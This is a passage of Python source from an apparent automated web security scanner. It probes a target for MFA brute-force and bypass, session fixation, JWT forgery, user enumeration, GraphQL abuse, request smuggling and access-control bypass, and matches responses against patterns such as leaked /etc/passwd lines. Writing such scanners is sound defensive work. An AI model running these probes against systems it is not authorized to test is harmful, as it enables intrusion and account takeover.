                            details = "Token with mfa_verified=false did not return protected data"
                    elif vuln_type == "brute_mfa":
                        if code == 200 and any(k in resp_body for k in [
                            "success", "verified", "token", "access_token", "authenticated"
                        ]):
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.CRITICAL
                            details = f"MFA code accepted: {description}"
                        elif code == 429:
                            status = TestStatus.PASSED
                            level = None
                            details = f"MFA brute force rate-limited ({code}): {description}"
                        elif code in (400, 401, 403):
                            status = TestStatus.PASSED
                            level = None
                            details = f"MFA code rejected ({code}): {description}"
                        else:
                            status = TestStatus.PASSED
                            level = None
                            details = f"MFA verify returned {code}: {description}"
                    elif vuln_type == "disable_mfa":
                        if code == 200 and any(k in resp_body for k in [
                            "updated", "success", "disabled", "false"
                        ]):
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.CRITICAL
                            details = f"MFA disabled via profile update without re-authentication: {description}"
                        elif code in (400, 401, 403):
                            status = TestStatus.PASSED
                            level = None
                            details = f"MFA disable correctly protected ({code}): {description}"
                        else:
                            status = TestStatus.PASSED
                            level = None
                            details = f"MFA disable test returned {code}: {description}"
                    elif vuln_type == "backup_code":
                        if code == 200 and any(k in resp_body for k in ["verified", "success", "token"]):
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.HIGH
                            details = f"MFA backup code accepted: {description}"
                        else:
                            status = TestStatus.PASSED
                            level = None
                            details = f"MFA backup code rejected ({code}): {description}"
                    else:
                        status = TestStatus.PASSED
                        level = None
                        details = f"MFA test returned {code}: {description}"

                except Exception as e:
                    status, level, details = TestStatus.ERROR, None, str(e)

                results.append(TestResult(
                    id=test_id,
                    category="Authentication Flow",
                    test_name=f"MFA: {description[:50]}",
                    status=status,
                    vulnerability_level=level,
                    target_url=urljoin(config.target_url, endpoint),
                    method=method,
                    payload=body[:80] if isinstance(body, str) else None,
                    response_code=getattr(resp, "status", None),
                    response_time=elapsed,
                    service_name="scanner",
                    details=details,
                    recommendations=(
                        "Rate-limit MFA verification attempts (max 3-5 tries); "
                        "require re-authentication to disable MFA; "
                        "use time-limited codes (30s TOTP); "
                        "enforce MFA check at the middleware level, not just UI"
                    ),
                ))

            # --- 4. Session management & JWT abuse ---
            session_payloads = self.payload_db.get_session_abuse_payloads()
            if ic["max_payloads"]:
                session_payloads = session_payloads[: ic["max_payloads"]]

            for description, endpoint, method, headers, body, vuln_type in session_payloads:
                test_id = f"{scan_id}-auth-sess-{uuid.uuid4().hex[:16]}"
                resp = None
                elapsed = 0.0
                t0 = time.time()
                try:
                    kwargs = {"headers": headers}
                    if body:
                        kwargs["raw_body"] = body.encode() if isinstance(body, str) else None

                    resp = await client.make_async_request(method, endpoint, **kwargs)
                    elapsed = time.time() - t0
                    code = getattr(resp, "status", 0)
                    resp_body = getattr(resp, "text_content", "").lower()
                    resp_headers = getattr(resp, "headers", {}) or {}
                    set_cookie = resp_headers.get("set-cookie", resp_headers.get("Set-Cookie", ""))

                    if code == 404:
                        status = TestStatus.PASSED
                        level = None
                        details = f"Endpoint not found: {endpoint}"
                    elif vuln_type == "fixation":
                        if "ATTACKER_FIXED" in set_cookie or (
                            code == 200 and not set_cookie and "ATTACKER_FIXED" in headers.get("Cookie", "")
                        ):
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.HIGH
                            details = "Session fixation — server did not regenerate session ID after authentication"
                        elif code == 200 and set_cookie and "ATTACKER_FIXED" not in set_cookie:
                            status = TestStatus.PASSED
                            level = None
                            details = "Session ID rotated after login (fixation prevented)"
                        else:
                            status = TestStatus.PASSED
                            level = None
                            details = f"Session fixation test returned {code}"
                    elif vuln_type in ("jwt_none", "jwt_empty_sig"):
                        if code == 200 and any(k in resp_body for k in [
                            "user_id", "email", "profile", "username", "role"
                        ]):
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.CRITICAL
                            details = f"JWT vulnerability — {description}: protected data returned with invalid token"
                        elif code in (401, 403):
                            status = TestStatus.PASSED
                            level = None
                            details = f"JWT correctly rejected ({code}): {description}"
                        else:
                            status = TestStatus.PASSED
                            level = None
                            details = f"JWT test returned {code}: {description}"
                    elif vuln_type == "jwt_expired":
                        if code == 200 and any(k in resp_body for k in ["user_id", "email", "profile"]):
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.HIGH
                            details = "JWT expiration not enforced — expired token accepted"
                        elif code in (401, 403):
                            status = TestStatus.PASSED
                            level = None
                            details = "Expired JWT correctly rejected"
                        else:
                            status = TestStatus.PASSED
                            level = None
                            details = f"Expired JWT test returned {code}"
                    elif vuln_type in ("jwt_kid", "jwt_jwk"):
                        if code == 200 and any(k in resp_body for k in ["user_id", "email", "profile"]):
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.CRITICAL
                            details = f"JWT header injection — {description}: authentication bypassed"
                        elif code in (401, 403):
                            status = TestStatus.PASSED
                            level = None
                            details = f"JWT header injection rejected ({code}): {description}"
                        else:
                            status = TestStatus.PASSED
                            level = None
                            details = f"JWT header injection test returned {code}: {description}"
                    elif vuln_type == "logout_invalidation":
                        if code == 200 and any(k in resp_body for k in ["user_id", "email", "profile"]):
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.MEDIUM
                            details = "Session not invalidated after logout — old token still valid"
                        elif code in (401, 403):
                            status = TestStatus.PASSED
                            level = None
                            details = "Session properly invalidated after logout"
                        else:
                            status = TestStatus.PASSED
                            level = None
                            details = f"Logout invalidation test returned {code}"
                    elif vuln_type == "concurrent":
                        # For concurrent sessions, we just note the baseline
                        status = TestStatus.PASSED
                        level = None
                        details = f"Login endpoint returned {code} — concurrent session check requires multi-step"
                    else:
                        status = TestStatus.PASSED
                        level = None
                        details = f"Session test returned {code}: {description}"

                except Exception as e:
                    status, level, details = TestStatus.ERROR, None, str(e)

                results.append(TestResult(
                    id=test_id,
                    category="Authentication Flow",
                    test_name=f"Session: {description[:50]}",
                    status=status,
                    vulnerability_level=level,
                    target_url=urljoin(config.target_url, endpoint),
                    method=method,
                    payload=body[:80] if isinstance(body, str) else str(headers.get("Authorization", ""))[:80],
                    response_code=getattr(resp, "status", None),
                    response_time=elapsed,
                    service_name="scanner",
                    details=details,
                    recommendations=(
                        "Regenerate session IDs after authentication; "
                        "validate JWT signatures strictly (reject alg=none); "
                        "enforce token expiration; invalidate tokens on logout; "
                        "implement server-side session revocation"
                    ),
                ))

            # --- 5. User enumeration via auth responses ---
            enum_cases = [
                ("Valid-format email (nonexistent)",
                 "/api/auth/login/", "POST",
                 '{"username":"definitely_not_a_real_user_xyz123@example.com","password":"WrongPass1!"}'),
                ("Common admin username",
                 "/api/auth/login/", "POST",
                 '{"username":"admin","password":"WrongPassword!123"}'),
                ("Common user username",
                 "/api/auth/login/", "POST",
                 '{"username":"user","password":"WrongPassword!123"}'),
                ("Empty credentials",
                 "/api/auth/login/", "POST",
                 '{"username":"","password":""}'),
            ]

            responses_for_enum = []
            for description, endpoint, method, body in enum_cases:
                test_id = f"{scan_id}-auth-enum-{uuid.uuid4().hex[:16]}"
                resp = None
                elapsed = 0.0
                t0 = time.time()
                try:
                    resp = await client.make_async_request(
                        method, endpoint,
                        raw_body=body.encode(),
                        headers={"Content-Type": "application/json"},
                    )
                    elapsed = time.time() - t0
                    code = getattr(resp, "status", 0)
                    resp_body = getattr(resp, "text_content", "").lower()
                    responses_for_enum.append((description, code, resp_body, elapsed))

                    # Individual check for enumeration indicators
                    enum_indicators = [
                        "user not found", "no such user", "account does not exist",
                        "invalid username", "username not found", "no account",
                        "email not registered", "user does not exist",
                    ]
                    if any(ind in resp_body for ind in enum_indicators):
                        status = TestStatus.VULNERABLE
                        level = VulnerabilityLevel.MEDIUM
                        details = f"User enumeration — different error for invalid user: {description}"
                    else:
                        status = TestStatus.PASSED
                        level = None
                        details = f"Login response generic ({code}): {description}"

                except Exception as e:
                    status, level, details = TestStatus.ERROR, None, str(e)
                    responses_for_enum.append((description, 0, "", 0.0))

                results.append(TestResult(
                    id=test_id,
                    category="Authentication Flow",
                    test_name=f"User Enumeration: {description}",
                    status=status,
                    vulnerability_level=level,
                    target_url=urljoin(config.target_url, endpoint),
                    method=method,
                    payload=body[:80],
                    response_code=getattr(resp, "status", None),
                    response_time=elapsed,
                    service_name="scanner",
                    details=details,
                    recommendations=(
                        "Return identical error messages for valid/invalid credentials; "
                        "use consistent response timing; "
                        "implement account lockout and CAPTCHA after failed attempts"
                    ),
                ))

            # Timing-based enumeration check
            if len(responses_for_enum) >= 2:
                times = [r[3] for r in responses_for_enum if r[3] > 0]
                if times and max(times) > 0:
                    time_diff = max(times) - min(times)
                    if time_diff > 0.5:
                        test_id = f"{scan_id}-auth-enum-timing"
                        results.append(TestResult(
                            id=test_id,
                            category="Authentication Flow",
                            test_name="User Enumeration: Timing difference",
                            status=TestStatus.VULNERABLE,
                            vulnerability_level=VulnerabilityLevel.LOW,
                            target_url=urljoin(config.target_url, "/api/auth/login/"),
                            method="POST",
                            response_time=time_diff,
                            service_name="scanner",
                            details=(
                                f"Timing-based user enumeration possible — "
                                f"{time_diff:.2f}s difference between responses "
                                f"(valid vs invalid usernames)"
                            ),
                            recommendations=(
                                "Normalize authentication response times; "
                                "add constant-time comparison for credentials; "
                                "add random delay to mask timing differences"
                            ),
                        ))

        return results

    #--- API Security (NEW) ---

    async def _test_api_security(self, config: ScanConfig, scan_id: str) -> List[TestResult]:
        """
        Comprehensive API-specific security testing:
        - GraphQL introspection and attack queries
        - REST API content-type confusion
        - HTTP request smuggling indicators
        - JSON injection / prototype pollution
        - API versioning bypass
        - API endpoint discovery and method probing
        """
        results = []
        ic = config.get_intensity_config()

        async with SecurityHTTPClient(config) as client:

            # --- 1. GraphQL endpoint discovery & introspection ---
            graphql_endpoints = self.payload_db.get_graphql_endpoints()
            introspection_queries = self.payload_db.get_graphql_introspection_queries()

            discovered_graphql = []

            for gql_endpoint in graphql_endpoints:
                for query_payload, description in introspection_queries:
                    test_id = f"{scan_id}-api-gql-intro-{uuid.uuid4().hex[:16]}"
                    resp = None
                    elapsed = 0.0
                    t0 = time.time()
                    try:
                        resp = await client.make_async_request(
                            "POST", gql_endpoint,
                            raw_body=query_payload.encode(),
                            headers={"Content-Type": "application/json"},
                        )
                        elapsed = time.time() - t0
                        code = getattr(resp, "status", 0)
                        body = getattr(resp, "text_content", "").lower()

                        if code == 200 and any(k in body for k in [
                            "__schema", "__type", "querytype", "fields",
                            "mutationtype", "subscriptiontype",
                        ]):
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.MEDIUM
                            details = (
                                f"GraphQL introspection enabled at {gql_endpoint} — "
                                f"{description}: schema information exposed"
                            )
                            discovered_graphql.append(gql_endpoint)
                        elif code == 200 and "errors" in body and "did you mean" in body:
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.LOW
                            details = (
                                f"GraphQL field suggestions enabled at {gql_endpoint} — "
                                f"information leak via error messages"
                            )
                            discovered_graphql.append(gql_endpoint)
                        elif code in (400, 403, 404, 405):
                            status = TestStatus.PASSED
                            level = None
                            details = f"GraphQL introspection rejected ({code}) at {gql_endpoint}"
                        elif code == 200:
                            # Endpoint exists but introspection disabled
                            status = TestStatus.PASSED
                            level = None
                            details = f"GraphQL endpoint active but introspection disabled at {gql_endpoint}"
                            discovered_graphql.append(gql_endpoint)
                        else:
                            status = TestStatus.PASSED
                            level = None
                            details = f"No GraphQL service at {gql_endpoint} ({code})"
                    except Exception as e:
                        status, level, details = TestStatus.ERROR, None, str(e)

                    results.append(TestResult(
                        id=test_id,
                        category="API Security",
                        test_name=f"GraphQL Introspection: {description}",
                        status=status,
                        vulnerability_level=level,
                        target_url=urljoin(config.target_url, gql_endpoint),
                        method="POST",
                        payload=query_payload[:100],
                        response_code=getattr(resp, "status", None),
                        response_time=elapsed,
                        service_name="scanner",
                        details=details,
                        recommendations=(
                            "Disable introspection in production; "
                            "implement query depth limits; "
                            "use persisted queries / allowlists"
                        ),
                    ))

            # --- 2. GraphQL attack queries (on discovered endpoints) ---
            attack_queries = self.payload_db.get_graphql_attack_queries()
            if ic["max_payloads"]:
                attack_queries = attack_queries[: ic["max_payloads"]]

            # Use discovered endpoints or fallback to common ones
            target_gql_endpoints = list(set(discovered_graphql)) or graphql_endpoints[:3]

            for gql_endpoint in target_gql_endpoints:
                for query_payload, description, vuln_type in attack_queries:
                    test_id = f"{scan_id}-api-gql-atk-{uuid.uuid4().hex[:16]}"
                    resp = None
                    elapsed = 0.0
                    t0 = time.time()
                    try:
                        resp = await client.make_async_request(
                            "POST", gql_endpoint,
                            raw_body=query_payload.encode(),
                            headers={"Content-Type": "application/json"},
                        )
                        elapsed = time.time() - t0
                        code = getattr(resp, "status", 0)
                        body = getattr(resp, "text_content", "")
                        body_lower = body.lower()

                        if code == 404:
                            status = TestStatus.PASSED
                            level = None
                            details = f"GraphQL endpoint not found: {gql_endpoint}"
                        elif code == 403 or "blocked" in body_lower or "forbidden" in body_lower:
                            status = TestStatus.BLOCKED
                            level = None
                            details = f"GraphQL attack blocked: {description}"
                        elif vuln_type == "batch" and code == 200 and body.strip().startswith("["):
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.MEDIUM
                            details = (
                                f"GraphQL batch queries accepted at {gql_endpoint} — "
                                f"{description}: data harvesting / DoS risk"
                            )
                        elif vuln_type == "batch_dos" and code == 200:
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.HIGH
                            details = (
                                f"GraphQL batch DoS possible — 50 queries accepted "
                                f"at {gql_endpoint} in {elapsed:.1f}s"
                            )
                        elif vuln_type == "depth" and code == 200 and "data" in body_lower:
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.HIGH
                            details = (
                                f"GraphQL depth limit missing — {description} "
                                f"executed at {gql_endpoint}"
                            )
                        elif vuln_type == "alias" and code == 200 and body.count('"email"') > 1:
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.MEDIUM
                            details = (
                                f"GraphQL alias-based enumeration successful — "
                                f"multiple records returned via aliases at {gql_endpoint}"
                            )
                        elif vuln_type == "alias_mass" and code == 200 and "data" in body_lower:
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.HIGH
                            details = (
                                f"GraphQL mass alias query accepted — "
                                f"20 aliases in single query at {gql_endpoint}"
                            )
                        elif vuln_type == "mutation" and code == 200 and any(
                            k in body_lower for k in ["id", "role", "admin", "created", "deleted"]
                        ):
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.CRITICAL
                            details = (
                                f"GraphQL mutation accepted without auth — "
                                f"{description} at {gql_endpoint}"
                            )
                        elif vuln_type == "sqli" and code == 200 and any(
                            k in body_lower for k in ["sql syntax", "pg_query", "error"]
                        ):
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.HIGH
                            details = (
                                f"SQL injection through GraphQL variable — "
                                f"DB error leaked at {gql_endpoint}"
                            )
                        elif vuln_type == "suggestion" and code == 200 and "did you mean" in body_lower:
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.LOW
                            details = (
                                f"GraphQL field suggestions enabled — "
                                f"information disclosure at {gql_endpoint}"
                            )
                        elif vuln_type == "prototype_pollution" and code == 200:
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.HIGH
                            details = f"Prototype pollution via GraphQL accepted at {gql_endpoint}"
                        elif code == 400 and "complexity" in body_lower or "depth" in body_lower:
                            status = TestStatus.PASSED
                            level = None
                            details = f"Query complexity/depth limit enforced at {gql_endpoint}"
                        else:
                            status = TestStatus.PASSED
                            level = None
                            details = f"GraphQL attack rejected ({code}): {description}"

                    except Exception as e:
                        status, level, details = TestStatus.ERROR, None, str(e)

                    results.append(TestResult(
                        id=test_id,
                        category="API Security",
                        test_name=f"GraphQL Attack: {description[:50]}",
                        status=status,
                        vulnerability_level=level,
                        target_url=urljoin(config.target_url, gql_endpoint),
                        method="POST",
                        payload=query_payload[:100],
                        response_code=getattr(resp, "status", None),
                        response_time=elapsed,
                        service_name="scanner",
                        details=details,
                        recommendations=(
                            "Implement query depth and complexity limits; "
                            "disable batch queries or rate-limit them; "
                            "use persisted/allowlisted queries; "
                            "parameterize all resolvers; require auth on mutations"
                        ),
                    ))

            # --- 3. REST API content-type confusion & smuggling ---
            rest_attacks = self.payload_db.get_rest_api_attack_payloads()
            if ic["max_payloads"]:
                rest_attacks = rest_attacks[: ic["max_payloads"]]

            for description, method, endpoint, headers, body_payload, vuln_indicator in rest_attacks:
                test_id = f"{scan_id}-api-rest-{uuid.uuid4().hex[:16]}"
                resp = None
                elapsed = 0.0
                t0 = time.time()
                try:
                    kwargs = {"headers": headers}
                    if body_payload:
                        kwargs["raw_body"] = body_payload.encode() if isinstance(body_payload, str) else body_payload

                    resp = await client.make_async_request(method, endpoint, **kwargs)
                    elapsed = time.time() - t0
                    code = getattr(resp, "status", 0)
                    resp_body = getattr(resp, "text_content", "").lower()

                    if code == 404:
                        status = TestStatus.PASSED
                        level = None
                        details = f"Endpoint not found: {endpoint}"
                    elif code == 403 or "blocked" in resp_body or "waf" in resp_body:
                        status = TestStatus.BLOCKED
                        level = None
                        details = f"Attack blocked: {description}"
                    elif vuln_indicator == "xxe" and any(
                        k in resp_body for k in ["root:x:", "daemon:x:", "etc/passwd"]
                    ):
                        status = TestStatus.VULNERABLE
                        level = VulnerabilityLevel.CRITICAL
                        details = f"XXE via content-type confusion — file read confirmed: {description}"
                    elif vuln_indicator == "content_type" and code in (200, 201):
                        status = TestStatus.VULNERABLE
                        level = VulnerabilityLevel.MEDIUM
                        details = (
                            f"Content-type confusion accepted — {description}: "
                            f"server processed unexpected format ({code})"
                        )
                    elif vuln_indicator == "smuggling":
                        if code == 200 and elapsed > 5.0:
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.CRITICAL
                            details = (
                                f"HTTP request smuggling possible — "
                                f"timeout indicator ({elapsed:.1f}s): {description}"
                            )
                        elif code != 400:
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.HIGH
                            details = (
                                f"Request smuggling indicator — server did not reject "
                                f"ambiguous headers ({code}): {description}"
                            )
                        else:
                            status = TestStatus.PASSED
                            level = None
                            details = f"Smuggling probe rejected (400): {description}"
                    elif vuln_indicator == "json_pollution" and code in (200, 201):
                        if "admin" in resp_body:
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.HIGH
                            details = f"JSON duplicate key pollution accepted with privilege escalation: {description}"
                        else:
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.MEDIUM
                            details = f"JSON duplicate key handling may be inconsistent: {description}"
                    elif vuln_indicator == "prototype_pollution" and code in (200, 201):
                        status = TestStatus.VULNERABLE
                        level = VulnerabilityLevel.HIGH
                        details = f"Prototype pollution payload accepted: {description}"
                    elif vuln_indicator == "json_nesting" and code in (200, 201):
                        status = TestStatus.VULNERABLE
                        level = VulnerabilityLevel.MEDIUM
                        details = f"Deeply nested JSON accepted without depth limit: {description}"
                    elif vuln_indicator == "version_bypass" and code == 200:
                        status = TestStatus.VULNERABLE
                        level = VulnerabilityLevel.HIGH
                        details = (
                            f"API version bypass — {description}: "
                            f"non-existent API version returned content ({code})"
                        )
                    elif vuln_indicator == "method_override" and code == 200:
                        status = TestStatus.VULNERABLE
                        level = VulnerabilityLevel.HIGH
                        details = f"Method override accepted in REST context: {description}"
                    else:
                        status = TestStatus.PASSED
                        level = None
                        details = f"API attack rejected ({code}): {description}"

                except Exception as e:
                    status, level, details = TestStatus.ERROR, None, str(e)

                results.append(TestResult(
                    id=test_id,
                    category="API Security",
                    test_name=f"REST API: {description[:50]}",
                    status=status,
                    vulnerability_level=level,
                    target_url=urljoin(config.target_url, endpoint),
                    method=method,
                    payload=str(body_payload)[:100] if body_payload else str(headers),
                    response_code=getattr(resp, "status", None),
                    response_time=elapsed,
                    service_name="scanner",
                    details=details,
                    recommendations=(
                        "Strictly validate Content-Type headers; "
                        "reject ambiguous Transfer-Encoding; "
                        "normalize HTTP methods server-side; "
                        "enforce API versioning at the gateway level"
                    ),
                ))

            # --- 4. API endpoint discovery with method probing ---
            api_endpoints = self.payload_db.get_api_abuse_endpoints()
            if ic["max_endpoints"]:
                api_endpoints = api_endpoints[: ic["max_endpoints"]]

            for endpoint, methods_to_test, ep_description in api_endpoints:
                # OPTIONS probe first (information disclosure)
                test_id = f"{scan_id}-api-disc-{uuid.uuid4().hex[:16]}"
                resp = None
                elapsed = 0.0
                t0 = time.time()
                try:
                    resp = await client.make_async_request("OPTIONS", endpoint)
                    elapsed = time.time() - t0
                    code = getattr(resp, "status", 0)
                    allow_header = (getattr(resp, "headers", {}) or {}).get("allow", "")
                    resp_body = getattr(resp, "text_content", "").lower()

                    if code == 200 and allow_header:
                        allowed_methods = [m.strip() for m in allow_header.split(",")]
                        dangerous = [m for m in allowed_methods if m in ("PUT", "DELETE", "PATCH", "TRACE")]
                        if dangerous:
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.MEDIUM
                            details = (
                                f"OPTIONS reveals dangerous methods on {ep_description}: "
                                f"{allow_header} — {dangerous} may be exploitable"
                            )
                        else:
                            status = TestStatus.PASSED
                            level = None
                            details = f"OPTIONS on {ep_description}: Allow: {allow_header}"
                    elif code == 200 and "allow" in resp_body:
                        status = TestStatus.VULNERABLE
                        level = VulnerabilityLevel.LOW
                        details = f"OPTIONS endpoint active for {ep_description} — method information leaked in body"
                    elif code in (401, 403, 404, 405):
                        status = TestStatus.PASSED
                        level = None
                        details = f"OPTIONS correctly restricted on {ep_description} ({code})"
                    else:
                        status = TestStatus.PASSED
                        level = None
                        details = f"OPTIONS returned {code} for {ep_description}"
                except Exception as e:
                    status, level, details = TestStatus.ERROR, None, str(e)

                results.append(TestResult(
                    id=test_id,
                    category="API Security",
                    test_name=f"API Discovery: OPTIONS {ep_description}",
                    status=status,
                    vulnerability_level=level,
                    target_url=urljoin(config.target_url, endpoint),
                    method="OPTIONS",
                    response_code=getattr(resp, "status", None),
                    response_time=elapsed,
                    service_name="scanner",
                    details=details,
                    recommendations=(
                        "Disable OPTIONS in production or restrict to CORS preflight; "
                        "do not expose allowed methods to unauthenticated users"
                    ),
                ))

            # --- 5. JSON/API error handling disclosure ---
            error_trigger_payloads = [
                ("/api/users/undefined", "GET", "Non-existent resource"),
                ("/api/users/%00", "GET", "Null byte in path"),
                ("/api/users/{{template}}", "GET", "Template syntax in path"),
                ("/api/", "POST", "Empty POST to API root"),
                ("/api/users/", "POST", "Invalid JSON body"),
            ]

            for endpoint, method, description in error_trigger_payloads:
                test_id = f"{scan_id}-api-err-{uuid.uuid4().hex[:16]}"
                resp = None
                elapsed = 0.0
                t0 = time.time()
                try:
                    kwargs = {}
                    if method == "POST" and "Invalid JSON" in description:
                        kwargs["raw_body"] = b"{invalid json[[["
                        kwargs["headers"] = {"Content-Type": "application/json"}
                    elif method == "POST":
                        kwargs["raw_body"] = b""
                        kwargs["headers"] = {"Content-Type": "application/json"}

                    resp = await client.make_async_request(method, endpoint, **kwargs)
                    elapsed = time.time() - t0
                    code = getattr(resp, "status", 0)
                    body = getattr(resp, "text_content", "").lower()

                    # Check for verbose error messages
                    error_patterns = [
                        "traceback", "stack trace", "exception", "at line",
                        "file \"", "syntaxerror", "keyerror", "typeerror",
                        "valueerror", "module '", "django", "flask",
                        "express", "spring", "laravel", "rails",
                        "debug", "node_modules", "site-packages",
                        "internal server error",
                    ]
                    found_patterns = [p for p in error_patterns if p in body]

                    if found_patterns and code in (400, 404, 500):
                        status = TestStatus.VULNERABLE
                        level = VulnerabilityLevel.MEDIUM
                        details = (
                            f"Verbose API error response — {description}: "
                            f"stack trace / framework info leaked: {found_patterns[:3]}"
                        )
                    elif code == 500:
                        status = TestStatus.VULNERABLE
                        level = VulnerabilityLevel.LOW
                        details = f"API returns 500 for {description} — potential info leak"
                    else:
                        status = TestStatus.PASSED
                        level = None
                        details = f"API error handling secure for {description} ({code})"

                except Exception as e:
                    status, level, details = TestStatus.ERROR, None, str(e)

                results.append(TestResult(
                    id=test_id,
                    category="API Security",
                    test_name=f"API Error Handling: {description}",
                    status=status,
                    vulnerability_level=level,
                    target_url=urljoin(config.target_url, endpoint),
                    method=method,
                    response_code=getattr(resp, "status", None),
                    response_time=elapsed,
                    service_name="scanner",
                    details=details,
                    recommendations=(
                        "Return generic error messages in production; "
                        "disable debug/stack traces; "
                        "use structured error responses without framework details"
                    ),
                ))

        return results

    #--- Broken Access Control (NEW) ---

    async def _test_broken_access_control(self, config: ScanConfig, scan_id: str) -> List[TestResult]:
        """
        Comprehensive broken access control testing:
        - Privilege escalation via parameter tampering
        - HTTP method override bypass
        - Access control bypass via headers
        - Forced browsing to admin endpoints
        - Function-level access control
        """
        results = []
        ic = config.get_intensity_config()

        async with SecurityHTTPClient(config) as client:
            # --- 1. Privilege escalation via parameter tampering ---
            escalation_payloads = self.payload_db.get_privilege_escalation_payloads()
            if ic["max_payloads"]:
                escalation_payloads = escalation_payloads[: ic["max_payloads"]]

            escalation_targets = [
                ("/api/users/profile/", "PUT"),
                ("/api/users/profile/", "PATCH"),
                ("/api/account/", "PUT"),
                ("/api/account/settings/", "PUT"),
                ("/api/users/me/", "PUT"),
                ("/api/users/me/", "PATCH"),
                ("/api/register/", "POST"),
                ("/api/auth/register/", "POST"),
                ("/api/signup/", "POST"),
            ]

            async def _probe_escalation(endpoint, method, payload):
                test_id = f"{scan_id}-bac-esc-{uuid.uuid4().hex[:16]}"
                resp = None
                elapsed = 0.0
                t0 = time.time()
                try:
                    resp = await client.make_async_request(
                        method, endpoint,
                        json_body=payload,
                        inject_as="json",
                    )
                    elapsed = time.time() - t0
                    code = getattr(resp, "status", 0)
                    body = getattr(resp, "text_content", "").lower()

                    # Check if privileged fields were accepted
                    priv_indicators = [
                        "admin", "superuser", "root", "premium",
                        "enterprise", "unlimited", "verified",
                    ]
                    accepted_priv = any(p in body for p in priv_indicators)

                    if code in (400, 403, 422):
                        status = TestStatus.PASSED
                        level = None
                        details = f"Privilege escalation rejected ({code}): {list(payload.keys())}"
                    elif code == 404:
                        status = TestStatus.PASSED
                        level = None
                        details = f"Endpoint not found: {endpoint}"
                    elif code == 401:
                        status = TestStatus.PASSED
                        level = None
                        details = f"Authentication required: {endpoint}"
                    elif code == 200 and accepted_priv:
                        status = TestStatus.VULNERABLE
                        level = VulnerabilityLevel.CRITICAL
                        details = (
                            f"Privilege escalation — {method} {endpoint} accepted "
                            f"privileged fields: {list(payload.keys())}"
                        )
                    elif code in (200, 201):
                        status = TestStatus.VULNERABLE
                        level = VulnerabilityLevel.HIGH
                        details = (
                            f"Mass assignment possible — {method} {endpoint} accepted "
                            f"unfiltered fields: {list(payload.keys())}"
                        )
                    else:
                        status = TestStatus.PASSED
                        level = None
                        details = f"Response {code} for privilege escalation attempt"

                except Exception as e:
                    status, level, details = TestStatus.ERROR, None, str(e)

                return TestResult(
                    id=test_id,
                    category="Broken Access Control",
                    test_name=f"Privilege Escalation {method} {endpoint}",
                    status=status,
                    vulnerability_level=level,
                    target_url=urljoin(config.target_url, endpoint),
                    method=method,
                    payload=str(payload),
                    response_code=getattr(resp, "status", None),
                    response_time=elapsed,
                    service_name="scanner",
                    details=details,
                    recommendations=(
                        "Use explicit allowlists for writable fields; "
                        "never bind raw request body to model; "
                        "validate role/permission changes through separate admin endpoints"
                    ),
                )

            tasks = [
                _probe_escalation(endpoint, method, payload)
                for endpoint, method in escalation_targets
                for payload in escalation_payloads
            ]
            results.extend(await asyncio.gather(*tasks))

            # --- 2. Access control bypass via headers ---
            bypass_headers = self.payload_db.get_access_control_bypass_headers()
            if ic["max_payloads"]:
                bypass_headers = bypass_headers[: ic["max_payloads"]]

            admin_endpoints = [
                ("/api/admin/", "GET"),
                ("/api/admin/users/", "GET"),
                ("/api/admin/config/", "GET"),
                ("/api/admin/dashboard/", "GET"),
                ("/api/admin/settings/", "GET"),
                ("/api/internal/", "GET"),
                ("/api/internal/metrics/", "GET"),
                ("/admin/", "GET"),
                ("/admin/panel/", "GET"),
                ("/management/", "GET"),
            ]

            async def _probe_header_bypass(endpoint, method, headers):
                test_id = f"{scan_id}-bac-hdr-{uuid.uuid4().hex[:16]}"
                resp = None
                elapsed = 0.0
                t0 = time.time()
                try:
                    resp = await client.make_async_request(
                        method, endpoint,
                        headers=headers,
                    )
                    elapsed = time.time() - t0
                    code = getattr(resp, "status", 0)
                    body = getattr(resp, "text_content", "").lower()

                    admin_content = any(k in body for k in [
                        "admin", "dashboard", "users", "settings",
                        "configuration", "management", "system",
                        "metrics", "internal",
                    ])

                    if code in (401, 403):
                        status = TestStatus.PASSED
                        level = None
                        details = f"Access denied ({code}) with bypass headers on {endpoint}"
                    elif code == 404:
                        status = TestStatus.PASSED
                        level = None
                        details = f"Endpoint not found: {endpoint}"
                    elif code == 200 and admin_content:
                        status = TestStatus.VULNERABLE
                        level = VulnerabilityLevel.CRITICAL
                        details = (
                            f"Access control bypass — admin content accessible via "
                            f"header manipulation: {list(headers.keys())} on {endpoint}"
                        )
                    elif code == 200:
                        status = TestStatus.VULNERABLE
                        level = VulnerabilityLevel.HIGH
                        details = (
                            f"Possible access control bypass — {endpoint} returned 200 "
                            f"with headers: {list(headers.keys())}"
                        )
                    else:
                        status = TestStatus.PASSED
                        level = None
                        details = f"Response {code} for header bypass attempt on {endpoint}"

                except Exception as e:
                    status, level, details = TestStatus.ERROR, None, str(e)

                return TestResult(
                    id=test_id,
                    category="Broken Access Control",
                    test_name=f"Header Bypass {endpoint} [{list(headers.keys())[0]}]",
                    status=status,
                    vulnerability_level=level,
                    target_url=urljoin(config.target_url, endpoint),
                    method=method,
                    payload=str(headers),
                    response_code=getattr(resp, "status", None),
                    response_time=elapsed,
